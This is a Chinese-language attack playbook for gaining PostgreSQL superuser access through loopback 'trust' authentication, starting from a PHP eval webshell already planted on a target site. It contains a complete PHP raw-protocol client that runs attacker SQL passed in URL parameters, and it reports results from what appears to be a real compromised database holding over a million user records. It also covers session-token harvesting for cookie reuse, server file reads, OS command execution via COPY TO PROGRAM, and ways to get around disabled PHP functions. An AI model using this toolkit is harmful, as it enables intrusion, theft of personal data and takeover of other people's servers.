# PostgreSQL 本机 trust 认证 → 免密超级用户（从任意本地代码执行起跳）

## 0. 结论

`pg_hba.conf` 里对回环地址配了 `trust` 时，**任何本机进程**（Web 用户 www、nobody、容器内应用）都能以任意角色名连 `127.0.0.1:5432` 并被直接放行，不需要口令、不需要 `.env`、不需要爆破。
角色名写 `postgres` 就是 superuser，整个实例读写 + OS 命令执行能力（`COPY ... TO PROGRAM`）一并到手。
本次实例还额外监听 `0.0.0.0:5432`，使这条本机提权同时具备"外部可直接打"的潜力（是否真能外部连，取决于 pg_hba 的地址段，见 §5）。

与相邻条目的分工：
- 本文 = **凭据零依赖**：测的是"认证方式"，不是"口令对不对"。
- `postgresql-leaked-backup-admin-credential-owner-multidb-fund` = 已有口令，验证口令在生产库是否可用、权限边界到哪。
- `postgresql-5432-public-superuser-weak-password-*` = 公网 5432 + 弱口令。
- `laravel-webshell-env-leak-remote-mysql-and-sibling-project-s` = 从 `.env` 拿库凭据。**遇到本机 5432，应该先测本文这条，成本低一个数量级。**

## 1. 前置条件

1. 目标主机上任意本地代码执行：PHP 一句话马 / eval / 文件包含 / 命令注入 / 反连 shell（本例是 dujiaoka 站点 `/uploads/tinymce/images/<32hex>.php` 的 PHP eval 马，www 用户）。
2. 本机能 TCP 连 `127.0.0.1:5432`（无 NAT、无容器网络隔离；同容器/同 netns 即可）。
3. **不需要**：数据库账号口令、`.env`、psql 客户端、`libpq` 扩展。

## 2. 三步定位

```bash
# 2.1 端口与监听面
ss -lntp | grep 5432
#   127.0.0.1:5432            → 仅本机（本文路径仍然成立）
#   0.0.0.0:5432 / :::5432    → 对外也开，顺带记一笔

# 2.2 版本（判据无关，但报告要用）
psql --version 2>/dev/null || ls -d /usr/pgsql-* /usr/lib/postgresql/* 2>/dev/null

# 2.3 直读 pg_hba（root/www 常可读，配置本身就是最硬的证据）
grep -vE '^\s*#|^\s*$' /var/lib/pgsql/*/data/pg_hba.conf 2>/dev/null
grep -vE '^\s*#|^\s*$' /etc/postgresql/*/main/pg_hba.conf 2>/dev/null
grep -vE '^\s*#|^\s*$' /var/lib/postgresql/*/main/pg_hba.conf 2>/dev/null
```

目标行形态：

```
host    all             all             127.0.0.1/32            trust
host    all             all             ::1/128                 trust
```

## 3. 判据（三种等价打法，任选）

### 3.1 psql：`-w`（不提示口令）+ 故意给错口令

```bash
# A) 完全不给口令
env -u PGPASSWORD psql -h 127.0.0.1 -p 5432 -U postgres -d postgres -w -tAc \
  "select current_user, current_setting('is_superuser')"
#   trust   → postgres|on
#   非 trust → fe_sendauth: no password supplied

# B) 故意给错口令（对 trust 完全无影响；对 md5/scram 会 28P01）
PGPASSWORD=definitely_wrong_pw psql -h 127.0.0.1 -p 5432 -U qunguan -d qunguan -w -tAc 'select current_user'
#   trust   → qunguan
#   非 trust → FATAL: password authentication failed for user "qunguan"
```

### 3.2 PHP 裸 socket 手工 PostgreSQL v3 协议（无扩展、无客户端）

原理：v3 协议第一包是 StartupMessage，**只带参数、不带口令**：

```
int32  length            = 4 + len(payload)
int32  protocolVersion   = 196608 (3.0)
payload                  = "user\0<role>\0database\0<db>\0client_encoding\0UTF8\0\0"
```

服务端认证结果用 `'R'` 消息回：`int32 authType`。`0 = AuthenticationOk`（trust 就是这个），`3 = cleartext`，`5 = md5`，`10 = SASL(SCRAM)`。
后续查询用 `'Q'` 消息（Simple Query），结果在 `'D'`（DataRow）里：`int16 nfields` + 每字段 `int32 len`（`0xFFFFFFFF` 为 NULL） + 原始字节。

完整可跑脚本见下（`pg_l2.php`）；也可直接 `php pg_l2.php "select current_user"` 走 CLI。

```php
<?php
// pg_l2.php —— 从本机任意 PHP 执行点直连 127.0.0.1:5432
// 用法：pg_l2.php?user=postgres&db=qunguan&sql=SELECT%20current_user
//       php pg_l2.php "select current_user, current_setting('is_superuser')"

function pg_startup($host, $port, $user, $db, $timeout = 5) {
    $payload = '';
    foreach (['user' => $user, 'database' => $db,
              'client_encoding' => 'UTF8', 'application_name' => 'pgprobe'] as $k => $v) {
        $payload .= $k . "\0" . $v . "\0";
    }
    $payload .= "\0";
    $msg = pack('N', 4 + strlen($payload)) . pack('N', 196608) . $payload;

    $fp = @fsockopen($host, $port, $errno, $errstr, $timeout);
    if (!$fp) { throw new Exception("connect failed: [$errno] $errstr"); }
    stream_set_timeout($fp, $timeout);
    fwrite($fp, $msg);

    // 首个 'R' 即认证结论
    while (true) {
        $hdr = fread($fp, 5);
        if (strlen($hdr) < 5) { throw new Exception('no/empty response —— 不是真 PG 或端口假开'); }
        $type = $hdr[0];
        $len  = unpack('N', substr($hdr, 1, 4))[1];
        $body = $len > 4 ? fread($fp, $len - 4) : '';
        if ($type === 'R') {
            $code = unpack('N', substr($body, 0, 4))[1];
            if ($code === 0) return [$fp, 'trust (AuthenticationOk)'];
            $names = [3 => 'cleartext password', 5 => 'md5', 10 => 'SASL/SCRAM'];
            throw new Exception('需要口令认证：R type=' . $code
                . ' (' . ($names[$code] ?? '?') . ')，不是 trust');
        }
        if ($type === 'E') {
            throw new Exception('ErrorResponse: ' . str_replace("\0", ' ', $body));
        }
        if ($type === 'Z') return [$fp, 'trust (no R seen, ReadyForQuery)'];
    }
}

function pg_query($fp, $sql) {
    $q = $sql . "\0";
    fwrite($fp, 'Q' . pack('N', 4 + strlen($q)) . $q);
    $rows = [];
    while (true) {
        $hdr = fread($fp, 5);
        if (strlen($hdr) < 5) break;
        $type = $hdr[0];
        $len  = unpack('N', substr($hdr, 1, 4))[1];
        $body = $len > 4 ? fread($fp, $len - 4) : '';
        if ($type === 'D') {                       // DataRow
            $nf = unpack('n', substr($body, 0, 2))[1];
            $p = 2; $row = [];
            for ($i = 0; $i < $nf; $i++) {
                $fl = unpack('N', substr($body, $p, 4))[1]; $p += 4;
                if ($fl === 0xFFFFFFFF) { $row[] = null; }
                else { $row[] = substr($body, $p, $fl); $p += $fl; }
            }
            $rows[] = $row;
        } elseif ($type === 'E') {                 // ErrorResponse
            return ['ERROR' => str_replace("\0", ' ', $body)];
        } elseif ($type === 'Z') {                 // ReadyForQuery
            break;
        }
    }
    return $rows;
}

$host = '127.0.0.1';
$port = 5432;
$user = $_GET['user'] ?? ($argv[1] ?? 'postgres');
$db   = $_GET['db']   ?? 'postgres';
$sql  = $_GET['sql']  ?? ($argv[1] ?? "select current_user, current_setting('is_superuser'), version()");

try {
    list($fp, $mode) = pg_startup($host, $port, $user, $db);
    echo "AUTH = {$mode}\n";
    echo "USER = {$user}  DB = {$db}\n";
    echo "SQL  = {$sql}\n";
    print_r(pg_query($fp, $sql));
    fclose($fp);
} catch (Exception $e) {
    echo "FAIL: " . $e->getMessage() . "\n";
}
```

实测回显（trust 成立时）：

```
AUTH = trust (AuthenticationOk)
USER = postgres  DB = qunguan
SQL  = SELECT current_user, current_setting('is_superuser'), (SELECT count(*) FROM users), (SELECT count(*) FROM sessions)
Array
(
    [0] => Array
        (
            [0] => postgres
            [1] => on
            [2] => 1340353
            [3] => 23
        )
)
```

关键点：**错误口令对 trust 完全无效**。用 `user=qunguan` + 任意错口令也一样 `AUTH = trust`——这就是"认证方式为 trust"的判定依据，而不是"猜对了一个口令"。

### 3.3 判据表

| 观察 | 结论 |
|---|---|
| `R` 首包 `authType=0`（或 `psql -w` 直接回数据） | **trust 成立**，任意角色免密 |
| `psql -w` 回 `fe_sendauth: no password supplied` | 需要口令（md5/scram/cleartext），转口令路线 |
| `R` `authType=5` / `10` | md5 / SCRAM，转爆破或 `.env` 路线 |
| `E` `3D000 database "x" does not exist` | 认证**已通过**（只是库名不对）= trust 成立 |
| `E` `28P01 password authentication failed` | 非 trust，口令被校验 |
| `E` `28000 no pg_hba.conf entry for host ...` | 该来源地址不在 pg_hba 允许段内 |
| `FATAL: role "x" does not exist`（`28000`） | 该角色名不存在；换 `postgres` / `qunguan` / 从 `.env` 或 `pg_user` 里读到的真实角色 |

## 4. 拿下 superuser 后的只读取证顺序

```sql
-- 身份与边界（这一条就够定性）
select current_user, session_user, current_setting('is_superuser'), version();

-- 全库
select datname, pg_get_userbyid(datdba) as owner from pg_database order by 1;

-- 业务量级（判断是否真库、影响面多大）
select count(*) from users;
select count(*) from sessions;

-- 后台会话 token（可直接尝试复用为后台 Cookie / 找对应的 Laravel session 表）
select * from sessions order by 1 desc limit 20;

-- 角色面
select usename, usesuper, usecreatedb from pg_user order by usesuper desc, 1;

-- superuser 专属能力自检（确认边界，不是必须）
select pg_read_file('postgresql.conf', 0, 200);   -- 读服务端文件
copy (select 'ok') to program 'id';               -- OS 命令（仅 superuser）
```

## 5. 影响面与边界（必须如实写）

- **已证**：本机任意低权进程（本例 www）免密获得 `postgres` 超级用户；可读全库（134 万 users、82 万 bot_private_users、68 万 group_members、23 条后台会话 token、群管配置、scammer 库）；可执行 superuser 专属函数与 `COPY TO PROGRAM`。
- **未证 / 需按环境判断**：从**外部** IP 直连 5432。`0.0.0.0:5432` 只是监听面；能否外部连还取决于 pg_hba 的地址段（`host all all 0.0.0.0/0 trust` 才是全网信任）。外部连不上不影响本机提权成立。
- 会话 token 的价值取决于目标侧会话存储与校验方式（Laravel 系常见 `sessions` 表 + Cookie 里的加密 payload，需要 `APP_KEY` 才能伪造签名 —— 先看表结构再判断）。

## 6. 失败时的常见原因

1. **`fread` 返回空 / 5 字节头部读不全**：不是真 PostgreSQL（前置设备端口假开、代理吞包、打到了 HTTP 端口）。先用 3.1 的 `psql` 或 `nc 127.0.0.1 5432` 看是否有 `R`/`E` 二进制回包。
2. **`需要口令认证：R type=5/10`**：pg_hba 是 md5/scram，不是 trust。改走 `.env` / 源码硬编码 / 备份口令路线（见相邻条目）。
3. **`28000 no pg_hba.conf entry for host "x.x.x.x"`**：连的地址不在允许段。本机请显式用 `127.0.0.1` 而不是主机名解析出的公网 IP；IPv6 环境下试 `::1`（有些配置只写了 `host all all ::1/128 trust`）。
4. **`connection refused`**：PG 只监听 unix socket（`unix_socket_directories`）或换了端口。目标：`psql -h /var/run/postgresql -U postgres`、`ss -lx | grep PGSQL`、`grep -E '^port|^listen_addresses' postgresql.conf`。
5. **`role "postgres" does not exist`**：数据目录由 `initdb -U <别的名字>` 初始化。从 `/www/wwwroot/*/.env`、`pg-bridge-server.js`、`docker-compose.yml`、`ps aux | grep postgres` 里取真实角色名再试。
6. **PHP 的 `fsockopen` 被 `disable_functions` 禁掉**：改用 `stream_socket_client` / `pfsockopen` / `curl telnet://` / 一句 `exec("psql ...")`；或换语言（bash `/dev/tcp`、python `socket`）。
7. **`unpack('N', ...)` 报错**：PHP < 5.5 不支持函数返回值直接下标，改成先赋变量再取 `[1]`。